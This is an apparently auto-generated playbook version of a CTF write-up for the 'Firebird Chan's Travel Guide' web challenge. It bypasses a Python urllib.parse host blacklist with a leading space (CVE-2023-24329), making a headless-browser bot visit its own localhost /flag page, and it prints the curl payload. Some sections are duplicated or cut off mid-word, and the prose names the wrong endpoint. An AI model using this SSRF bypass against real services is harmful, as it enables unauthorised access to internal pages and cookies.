# Firebird Chan's Travel Guide

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5058BE765CA280E`
> Repository: siunam321/CTF-Writeups
> Original path: HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Travel-Guide/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Travel-Guide/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** HKUST Firebird CTF Competition 2025
**Difficulty:** 

## Description

Solved by: @siunam 7 solves / 736 points Author: @vow Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 7 solves / 736 points Author: @vow Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Firebird Chan's Travel Guide and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

curl, python, strings, file

## Phases

### enumeration: Enumeration

Index page: Hmm... Nothing weird in here. Let's read this web application's source code to understand what's going on. In this challenge, we can download a file: After a quick reading, we can have the following findings: 1. This web application is written in Python, with Flask web application framework 2. The POST route /visit simulates a user, which opens a new headless Chrome browser and goes to our given URL Let's dive deeper into the source code! First off, what's our objective in this chall

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|15:13:01(HKT)]
└> file source.zip
source.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|15:13:02(HKT)]
└> unzip source.zip
Archive:  source.zip
  inflating: Dockerfile
  inflating: env/app.py
  inflating: env/templates/flag.html
  inflating: env/templates/index.html
  inflating: env/templates/visit.html
```

**Expected:** from flask import Flask, render_template, Response, request, abort, make_response
[...]
import jwt
[...]
FLAG = os.getenv("FLAG")
JWT_SECRET = os.urandom(32)
blacklist = ["127.0.0.1", "localhost", "0.0.0.0"]
[...]
@app.route('/flag', methods=['GET'])
def flag():
    try:
        if request.remote_addr == "127.0.0.1":
            if 'jwt' in request.cookies:
                data = jwt.decode(request.cookies.get('jwt'), JWT_SECRET, algorithms=["HS256"])
                if any(host in data['given_url'] for host in blacklist):
                    resp = make_response(render_template('flag.html', message="Flag"))
                    resp.set_cookie('cookie', FLAG)
                    return resp
        [...]
    except:
        abort(500)
...
import urllib.parse
[...]
@app.route('/visit', methods=['POST'])
@limiter.limit('1 per 30 seconds')
def visit():
    [...]
    try:
        url = request.form.get('url')
        url_parsed = urllib.parse.urlparse(url)
        if any(host in url_parsed.netloc for host in blacklist):
            return render_template('visit.html', message="Don't visit my flag page >_<")
        else:
            [...]
    except:
        abort(500)
...
from seleniu

### enumeration: Enumeration (command 2)

Index page: Hmm... Nothing weird in here. Let's read this web application's source code to understand what's going on. In this challenge, we can download a file: After a quick reading, we can have the following findings: 1. This web application is written in Python, with Flask web application framework 2. The POST route /visit simulates a user, which opens a new headless Chrome browser and goes to our given URL Let's dive deeper into the source code! First off, what's our objective in this chall

```python
>>> import urllib.parse
>>> 
>>> urllib.parse.urlparse('http://127.0.0.1/')
ParseResult(scheme='http', netloc='127.0.0.1', path='/', params='', query='', fragment='')
>>> urllib.parse.urlparse(' http://127.0.0.1/')
ParseResult(scheme='', netloc='', path=' http://127.0.0.1/', params='', query='', fragment='')
```

**Expected:** from flask import Flask, render_template, Response, request, abort, make_response
[...]
import jwt
[...]
FLAG = os.getenv("FLAG")
JWT_SECRET = os.urandom(32)
blacklist = ["127.0.0.1", "localhost", "0.0.0.0"]
[...]
@app.route('/flag', methods=['GET'])
def flag():
    try:
        if request.remote_addr == "127.0.0.1":
            if 'jwt' in request.cookies:
                data = jwt.decode(request.cookies.get('jwt'), JWT_SECRET, algorithms=["HS256"])
                if any(host in data['given_url'] for host in blacklist):
                    resp = make_response(render_template('flag.html', message="Flag"))
                    resp.set_cookie('cookie', FLAG)
                    return resp
        [...]
    except:
        abort(500)
...
import urllib.parse
[...]
@app.route('/visit', methods=['POST'])
@limiter.limit('1 per 30 seconds')
def visit():
    [...]
    try:
        url = request.form.get('url')
        url_parsed = urllib.parse.urlparse(url)
        if any(host in url_parsed.netloc for host in blacklist):
            return render_template('visit.html', message="Don't visit my flag page >_<")
        else:
            [...]
    except:
        abort(500)
...
from seleniu

### exploitation: Exploitation

Armed with the above information, we can get the flag via sending a POST request to /flag with parameter url= http://127.0.0.1/flag. By doing so, the parsed hostname will be an empty string, which passes the blacklist check. Then, the headless Chrome browser will go to http://127.0.0.1/flag. After Chrome's URL normalization, the URL will be http://127.0.0.1/flag, which means the bot has the flag cookie, and the cookie will be rendered to us. Flag: firebird{wow_CVE-2023-24329_challenge_very_cool_

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|16:30:05(HKT)]
└> curl -X POST http://phoenix-chal.firebird.sh:36007/visit --data-urlencode 'url= http://127.0.0.1/flag'
[...]
            [[{'domain': '127.0.0.1', 'httpOnly': False, 'name': 'cookie', 'path': '/', 'sameSite': 'Lax', 'secure': False, 'value': '<REDACTED_FLAG>'}, {'domain': '127.0.0.1', 'httpOnly': False, 'name': 'jwt', 'path': '/', 'sameSite': 'Lax', 'secure': False, 'value': 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJnaXZlbl91cmwiOiIgaHR0cDovLzEyNy4wLjAuMS9mbGFnIn0.5Z8ApQybDZXaw6qgkgdAPga56chdoVLnDdGiOfibLL4'}]]
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Travel-Guide/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chans-Travel-Guide/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
